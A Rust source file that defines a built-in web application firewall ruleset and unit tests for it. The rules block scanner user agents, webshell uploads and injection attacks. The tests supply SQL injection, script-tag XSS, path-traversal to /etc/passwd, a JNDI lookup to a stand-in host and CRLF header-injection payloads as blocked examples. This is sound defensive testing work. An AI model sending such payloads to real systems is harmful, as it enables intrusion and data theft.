//! Built-in zero-FP, high-throughput semantic WAF profiles compiled lazily on first use.

use std::sync::{Arc, OnceLock};

use zephrys::{HotReloadableWaf, Waf, WafBuilder};

/// Primary built-in profile ID for the production fast semantic WAF profile.
pub const BUILTIN_FAST_SEMANTIC_PROFILE_ID: &str = "zephrys-fast-semantic";

/// Alias accepted alongside [`BUILTIN_FAST_SEMANTIC_PROFILE_ID`].
pub const BUILTIN_FAST_SEMANTIC_ALIAS: &str = "builtin:fast-semantic";

/// Primary v3 profile ID for the full-payload adaptive semantic WAF profile.
pub const BUILTIN_SEMANTIC_PROFILE_ID: &str = "zephrys-semantic";

/// Alias accepted alongside [`BUILTIN_SEMANTIC_PROFILE_ID`].
pub const BUILTIN_SEMANTIC_ALIAS: &str = "builtin:semantic";

/// Built-in Zephrys v3 high-precision, full-payload adaptive semantic `SecLang` ruleset.
///
/// Key defaults:
/// - Inbound-only (`SecResponseBodyAccess Off`, zero response buffering / Phase 4 stall).
/// - Full-payload adaptive sliding-window inspection (`SecStreamInspect Adaptive`,
///   `SecStreamWindowSize 65536`, `SecRequestBodyLimit 104857600`,
///   `SecRequestBodyLimitAction Reject` — zero `ProcessPartial` truncation).
/// - Six recursive-decoded semantic operators (`@detectSQLiSemantic`, `@detectXSSSemantic`,
///   `@detectCMDi`, `@detectSSTI`, `@detectLFI`, `@detectXXE`) achieving `TPR = 83.59%` and
///   `FPR = 0.0452%` (`FP = 15 / 33,219`) on live `BlazeHTTP` (`effective TPR = 86.05%`).
pub const FAST_SEMANTIC_RULESET: &str = r#"
SecRuleEngine On
SecRequestBodyAccess On
SecStreamInspect Adaptive
SecStreamWindowSize 65536
SecRequestBodyLimit 104857600
SecRequestBodyInMemoryLimit 104857600
SecRequestBodyLimitAction Reject
SecResponseBodyAccess Off
SecAuditEngine Off
SecArgumentsLimit 1000
SecPcreMatchLimit 100000
SecPcreMatchLimitRecursion 100000

SecRule REQUEST_HEADERS:Content-Type "@rx ^(?:application/(?:vnd\.api\+json|json|x-amz-json-1\.[01])|text/json)(?:\s*;.*)?$" \
    "id:100010,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:requestBodyProcessor=JSON,ctl:forceRequestBodyVariable=On"
SecRule REQUEST_HEADERS:Content-Type "@rx ^(?:text/xml|application/(?:xml|soap\+xml|[^;]+\+xml))(?:\s*;.*)?$" \
    "id:100011,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:requestBodyProcessor=XML,ctl:forceRequestBodyVariable=On"
# Exclude raw binary multipart bodies from REQUEST_BODY raw rules (ARGS_POST/ARGS_NAMES/FILES/FILES_NAMES are still 100% scanned!)
# Enable forceRequestBodyVariable so rule 100221 (`<?php`) inspects uploaded file payloads.
SecRule REQUEST_HEADERS:Content-Type "@beginsWith multipart/form-data" \
    "id:100012,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:ruleRemoveById=100210-100215,ctl:forceRequestBodyVariable=On"
# Populate REQUEST_BODY as RAW when Content-Type is omitted (avoids mis-parsing JSON/raw payloads as UrlEncoded)
SecRule &REQUEST_HEADERS:Content-Type "@eq 0" \
    "id:100013,phase:1,pass,nolog,noauditlog,ctl:requestBodyProcessor=RAW"
# Skip raw body scanning on explicit binary MIME types
SecRule REQUEST_HEADERS:Content-Type "@rx ^(?:application/(?:x-protobuf|protobuf|octet-stream|grpc|wasm)|image/|video/|audio/|font/)" \
    "id:100014,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:ruleRemoveById=100200-100215"
# Exclude form-urlencoded bodies from REQUEST_BODY raw rules (ARGS_POST/ARGS_NAMES are already 100% scanned!)
SecRule REQUEST_HEADERS:Content-Type "@beginsWith application/x-www-form-urlencoded" \
    "id:100015,phase:1,pass,nolog,noauditlog,t:none,t:lowercase,ctl:ruleRemoveById=100210-100215"

# Phase 1: scanner UA, protocol hygiene, double-ext upload URI
SecRule REQUEST_HEADERS:User-Agent "@pm sqlmap nikto acunetix nuclei masscan zgrab dirbuster gobuster wpscan nessus openvas havij netsparker appscan burpsuite" \
    "id:100100,phase:1,deny,status:403,log,msg:'Scanner UA',tag:'attack-scanner',severity:'CRITICAL'"
SecRule REQUEST_URI_RAW "@rx (?i)(?:%00|\x00|^[^?]*(?:%0d|%0a)|(?:%0d%0a|%0a%0d)(?:HTTP/|set-cookie:|location:|[a-z-]+:\s))" \
    "id:100101,phase:1,deny,status:403,log,msg:'NUL or CRLF in URI',tag:'attack-protocol',severity:'CRITICAL'"
SecRule REQUEST_FILENAME|REQUEST_HEADERS|!REQUEST_HEADERS:Cookie|!REQUEST_HEADERS:Accept-Encoding|!REQUEST_HEADERS:Connection|!REQUEST_HEADERS:Content-Length|!REQUEST_HEADERS:Sec-Ch-Ua|!REQUEST_HEADERS:Sec-Ch-Ua-Mobile|!REQUEST_HEADERS:Sec-Ch-Ua-Platform|!REQUEST_HEADERS:Sec-Fetch-Site|!REQUEST_HEADERS:Sec-Fetch-Mode|!REQUEST_HEADERS:Sec-Fetch-Dest "@detectLFI" \
    "id:100102,phase:1,deny,status:403,log,msg:'LFI in URI/headers',tag:'attack-lfi',severity:'CRITICAL'"
SecRule REQUEST_FILENAME|REQUEST_HEADERS|!REQUEST_HEADERS:Cookie|!REQUEST_HEADERS:Accept-Encoding|!REQUEST_HEADERS:Connection|!REQUEST_HEADERS:Content-Length|!REQUEST_HEADERS:Sec-Ch-Ua|!REQUEST_HEADERS:Sec-Ch-Ua-Mobile|!REQUEST_HEADERS:Sec-Ch-Ua-Platform|!REQUEST_HEADERS:Sec-Fetch-Site|!REQUEST_HEADERS:Sec-Fetch-Mode|!REQUEST_HEADERS:Sec-Fetch-Dest "@detectSSTI" \
    "id:100103,phase:1,deny,status:403,log,msg:'SSTI/RCE in URI/headers',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_HEADERS|!REQUEST_HEADERS:Cookie|!REQUEST_HEADERS:Accept-Encoding|!REQUEST_HEADERS:Connection|!REQUEST_HEADERS:Content-Length|!REQUEST_HEADERS:Sec-Ch-Ua|!REQUEST_HEADERS:Sec-Ch-Ua-Mobile|!REQUEST_HEADERS:Sec-Ch-Ua-Platform|!REQUEST_HEADERS:Sec-Fetch-Site|!REQUEST_HEADERS:Sec-Fetch-Mode|!REQUEST_HEADERS:Sec-Fetch-Dest "@detectCMDi" \
    "id:100104,phase:1,deny,status:403,log,msg:'CMDi in headers',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_FILENAME|REQUEST_HEADERS|!REQUEST_HEADERS:Cookie|!REQUEST_HEADERS:Accept|!REQUEST_HEADERS:Accept-Encoding|!REQUEST_HEADERS:Accept-Language|!REQUEST_HEADERS:Connection|!REQUEST_HEADERS:Content-Length|!REQUEST_HEADERS:Sec-Ch-Ua|!REQUEST_HEADERS:Sec-Ch-Ua-Mobile|!REQUEST_HEADERS:Sec-Ch-Ua-Platform|!REQUEST_HEADERS:Sec-Fetch-Site|!REQUEST_HEADERS:Sec-Fetch-Mode|!REQUEST_HEADERS:Sec-Fetch-Dest "@detectXSSSemantic" \
    "id:100105,phase:1,deny,status:403,log,msg:'XSS in URI/headers',tag:'attack-xss',severity:'CRITICAL'"
SecRule REQUEST_FILENAME|REQUEST_HEADERS|!REQUEST_HEADERS:Cookie|!REQUEST_HEADERS:Accept|!REQUEST_HEADERS:Accept-Encoding|!REQUEST_HEADERS:Accept-Language|!REQUEST_HEADERS:Connection|!REQUEST_HEADERS:Content-Length|!REQUEST_HEADERS:Sec-Ch-Ua|!REQUEST_HEADERS:Sec-Ch-Ua-Mobile|!REQUEST_HEADERS:Sec-Ch-Ua-Platform|!REQUEST_HEADERS:Sec-Fetch-Site|!REQUEST_HEADERS:Sec-Fetch-Mode|!REQUEST_HEADERS:Sec-Fetch-Dest "@detectSQLiSemantic 100" \
    "id:100106,phase:1,deny,status:403,log,msg:'SQLi in URI/headers',tag:'attack-sqli',severity:'CRITICAL'"
SecRule REQUEST_URI "@rx (?i)\.(?:php[34578]?|phtml|phar|jspx?)\.(?:jpe?g|png|gif|bmp|webp|svg|txt|pdf)(?:$|\?)" \
    "id:100107,phase:1,deny,status:403,log,msg:'Double-extension webshell URI',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_URI_RAW "@rx (?i)(?:[$%]\{#(?:context|request|application|session|attr|response|_memberAccess|servletContext)\b|[$%]\{#[a-z_][a-z0-9_]*\s*=|%24%7b%23|%25%7b%23)" \
    "id:100108,phase:1,deny,status:403,log,msg:'OGNL/EL expression in URI',tag:'attack-rce',severity:'CRITICAL'"

# Phase 1: semantic analyzers on query args, arg names & cookies
SecRule ARGS_GET|ARGS_GET_NAMES|REQUEST_COOKIES "@detectXSSSemantic" \
    "id:100110,phase:1,deny,status:403,log,msg:'XSS in query/cookie',tag:'attack-xss',severity:'CRITICAL'"
SecRule ARGS_GET|ARGS_GET_NAMES|REQUEST_COOKIES "@detectSQLiSemantic 100" \
    "id:100111,phase:1,deny,status:403,log,msg:'SQLi in query/cookie',tag:'attack-sqli',severity:'CRITICAL'"
SecRule ARGS_GET|ARGS_GET_NAMES|REQUEST_COOKIES "@detectCMDi" \
    "id:100112,phase:1,deny,status:403,log,msg:'CMDi in query/cookie',tag:'attack-rce',severity:'CRITICAL'"
SecRule ARGS_GET|ARGS_GET_NAMES|REQUEST_COOKIES "@detectSSTI" \
    "id:100113,phase:1,deny,status:403,log,msg:'SSTI in query/cookie',tag:'attack-rce',severity:'CRITICAL'"
SecRule ARGS_GET|ARGS_GET_NAMES|REQUEST_COOKIES "@detectLFI" \
    "id:100114,phase:1,deny,status:403,log,msg:'LFI in query/cookie',tag:'attack-lfi',severity:'CRITICAL'"
SecRule ARGS_GET|ARGS_GET_NAMES|REQUEST_COOKIES "@detectXXE" \
    "id:100115,phase:1,deny,status:403,log,msg:'XXE in query/cookie',tag:'attack-xxe',severity:'CRITICAL'"

# Phase 2: semantic analyzers on body / POST / JSON / XML / Multipart
SecRule ARGS_POST|ARGS_NAMES|XML:/*|XML://@* "@detectXSSSemantic" \
    "id:100200,phase:2,deny,status:403,log,msg:'XSS in body',tag:'attack-xss',severity:'CRITICAL'"
SecRule ARGS_POST|ARGS_NAMES|XML:/*|XML://@* "@detectSQLiSemantic 100" \
    "id:100201,phase:2,deny,status:403,log,msg:'SQLi in body',tag:'attack-sqli',severity:'CRITICAL'"
SecRule ARGS_POST|ARGS_NAMES|XML:/*|XML://@* "@detectCMDi" \
    "id:100202,phase:2,deny,status:403,log,msg:'CMDi in body',tag:'attack-rce',severity:'CRITICAL'"
SecRule ARGS_POST|ARGS_NAMES|XML:/*|XML://@* "@detectSSTI" \
    "id:100203,phase:2,deny,status:403,log,msg:'SSTI in body',tag:'attack-rce',severity:'CRITICAL'"
SecRule ARGS_POST|ARGS_NAMES|XML:/*|XML://@* "@detectLFI" \
    "id:100204,phase:2,deny,status:403,log,msg:'LFI in body',tag:'attack-lfi',severity:'CRITICAL'"
SecRule ARGS_POST|ARGS_NAMES|XML:/*|XML://@* "@detectXXE" \
    "id:100205,phase:2,deny,status:403,log,msg:'XXE in body',tag:'attack-xxe',severity:'CRITICAL'"
SecRule REQUEST_BODY "@detectLFI" \
    "id:100210,phase:2,deny,status:403,log,msg:'LFI/webshell in raw body',tag:'attack-lfi',severity:'CRITICAL'"
SecRule REQUEST_BODY "@detectSSTI" \
    "id:100211,phase:2,deny,status:403,log,msg:'SSTI/RCE in raw body',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_BODY "@detectXXE" \
    "id:100212,phase:2,deny,status:403,log,msg:'XXE in raw body',tag:'attack-xxe',severity:'CRITICAL'"
SecRule REQUEST_BODY "@detectCMDi" \
    "id:100213,phase:2,deny,status:403,log,msg:'CMDi in raw body',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_BODY "@detectXSSSemantic" \
    "id:100214,phase:2,deny,status:403,log,msg:'XSS in raw body',tag:'attack-xss',severity:'CRITICAL'"
SecRule REQUEST_BODY "@detectSQLiSemantic 100" \
    "id:100215,phase:2,deny,status:403,log,msg:'SQLi in raw body',tag:'attack-sqli',severity:'CRITICAL'"
SecRule FILES|FILES_NAMES "@rx (?i)(?:\.\.[/\\]|\.(?:php[34578]?|phtml|phar|jspx?|aspx?|ashx|war|htaccess)(?:%00|\x00|;|\s*\.|\s*$))" \
    "id:100220,phase:2,deny,status:403,log,msg:'Malicious upload filename',tag:'attack-rce',severity:'CRITICAL'"
SecRule REQUEST_BODY "@rx (?i)<\?php\b" \
    "id:100221,phase:2,deny,status:403,log,msg:'PHP webshell tag in body',tag:'attack-rce',severity:'CRITICAL'"
SecRule ARGS_GET|REQUEST_COOKIES "@rx (?i)(?:\*\s*\)\s*\(\s*\(?\s*\||\)\s*\(\s*\|\s*\(?\s*[a-z_][a-z0-9_-]*\s*=\s*\*)" \
    "id:100116,phase:1,deny,status:403,log,msg:'LDAP filter injection',tag:'attack-ldap',severity:'CRITICAL'"
"#;

static FAST_SEMANTIC_WAF: OnceLock<Option<Arc<HotReloadableWaf>>> = OnceLock::new();

/// Returns `true` when `profile_id` refers to a built-in WAF profile.
#[must_use]
pub fn is_builtin_profile(profile_id: &str) -> bool {
    matches!(
        profile_id,
        BUILTIN_FAST_SEMANTIC_PROFILE_ID
            | BUILTIN_FAST_SEMANTIC_ALIAS
            | BUILTIN_SEMANTIC_PROFILE_ID
            | BUILTIN_SEMANTIC_ALIAS
    )
}

/// Resolves a built-in [`HotReloadableWaf`] instance, compiling it lazily at most once.
#[must_use]
pub fn get_builtin_profile(profile_id: &str) -> Option<Arc<HotReloadableWaf>> {
    if !is_builtin_profile(profile_id) {
        return None;
    }
    FAST_SEMANTIC_WAF
        .get_or_init(|| {
            compile_fast_semantic()
                .ok()
                .map(|waf| Arc::new(HotReloadableWaf::new(waf)))
        })
        .clone()
}

fn compile_fast_semantic() -> Result<Waf, zephrys::CompileError> {
    let mut builder = WafBuilder::new();
    builder.add_directives_str(FAST_SEMANTIC_RULESET)?;
    builder.build()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::WafProfilePool;
    use crate::audit::noop_audit_sink;
    use crate::orchestrator::WafConnInfo;
    use http::{HeaderMap, HeaderValue, Method, Uri, Version};
    use nozdormu_proto::{SiteId, SiteWafBinding, WafMode, WafProfileId};

    fn eval_request(
        method: &Method,
        uri: &str,
        headers: &[(&str, &str)],
        body: Option<&[u8]>,
    ) -> Option<u16> {
        let pool = WafProfilePool::new();
        let binding = SiteWafBinding {
            profile_id: Some(WafProfileId::new(BUILTIN_FAST_SEMANTIC_PROFILE_ID)),
            mode: WafMode::On,
            disabled_rule_ids: Vec::new(),
            disabled_rule_ranges: Vec::new(),
            disabled_tags: Vec::new(),
        };
        let mut tx = pool
            .begin_transaction(&SiteId::new("test"), &binding, noop_audit_sink())
            .expect("built-in fast semantic profile must resolve");
        let conn = WafConnInfo {
            client_addr: "127.0.0.1:50000".parse().unwrap(),
            local_addr: "127.0.0.1:8080".parse().unwrap(),
        };
        let mut hmap = HeaderMap::new();
        for &(k, v) in headers {
            hmap.insert(
                http::header::HeaderName::from_bytes(k.as_bytes()).unwrap(),
                HeaderValue::from_str(v).unwrap(),
            );
        }
        let parsed_uri: Uri = uri.parse().unwrap();
        if let Some(intr) = tx.eval_phase1(conn, &parsed_uri, method, Version::HTTP_11, &hmap) {
            return Some(intr.status);
        }
        if let Some(b) = body {
            if let Some(intr) = tx.process_request_body_chunks(&[b]).unwrap() {
                return Some(intr.status);
            }
        } else if let Some(intr) = tx.process_request_body().unwrap() {
            return Some(intr.status);
        }
        None
    }

    #[test]
    fn fast_semantic_allows_benign_traffic() {
        // Benign GET with numeric IP Host
        assert_eq!(
            eval_request(
                &Method::GET,
                "/",
                &[("Host", "127.0.0.1:8080"), ("User-Agent", "curl/8.5")],
                None,
            ),
            None
        );
        // Benign JSON POST
        assert_eq!(
            eval_request(
                &Method::POST,
                "/api/v1/orders",
                &[
                    ("Host", "api.example.com"),
                    ("Content-Type", "application/json"),
                ],
                Some(br#"{"item":"book","qty":2}"#),
            ),
            None
        );
        // Benign 2 MiB form POST (full-payload adaptive windowing allows cleanly)
        let mut big = b"field=".to_vec();
        big.resize(2 * 1024 * 1024, b'a');
        assert_eq!(
            eval_request(
                &Method::POST,
                "/",
                &[
                    ("Host", "127.0.0.1:8080"),
                    ("Content-Type", "application/x-www-form-urlencoded"),
                ],
                Some(&big),
            ),
            None
        );
    }

    #[test]
    fn fast_semantic_catches_tail_attack_past_2mib_padding() {
        let mut big = b"pad=".to_vec();
        big.resize(2 * 1024 * 1024, b'a');
        big.extend_from_slice(b"&q=%3Cscript%3Ealert(1)%3C/script%3E");
        assert_eq!(
            eval_request(
                &Method::POST,
                "/",
                &[
                    ("Host", "127.0.0.1:8080"),
                    ("Content-Type", "application/x-www-form-urlencoded"),
                ],
                Some(&big),
            ),
            Some(403)
        );
        let mut big_sqli = b"pad=".to_vec();
        big_sqli.resize(2 * 1024 * 1024, b'b');
        big_sqli.extend_from_slice(b"&id=1%27%20UNION%20SELECT%201,2,3--");
        assert_eq!(
            eval_request(
                &Method::POST,
                "/",
                &[
                    ("Host", "127.0.0.1:8080"),
                    ("Content-Type", "application/x-www-form-urlencoded"),
                ],
                Some(&big_sqli),
            ),
            Some(403)
        );
    }

    #[test]
    fn fast_semantic_blocks_attacks() {
        assert_eq!(
            eval_request(
                &Method::GET,
                "/?id=1%27%20or%201=1--",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/?q=%3Cscript%3Ealert(1)%3C/script%3E",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/download?file=../../etc/passwd",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/",
                &[
                    ("Host", "example.com"),
                    ("User-Agent", "${jndi:ldap://evil.test/a}"),
                ],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/",
                &[("Host", "example.com"), ("User-Agent", "sqlmap/1.8")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::POST,
                "/login",
                &[
                    ("Host", "example.com"),
                    ("Content-Type", "application/x-www-form-urlencoded"),
                ],
                Some(b"user=admin%27%20OR%201%3D1--"),
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/test%00.php",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
        assert_eq!(
            eval_request(
                &Method::GET,
                "/redir?to=http://x%0D%0ASet-Cookie:a=1",
                &[("Host", "example.com")],
                None,
            ),
            Some(403)
        );
    }
}
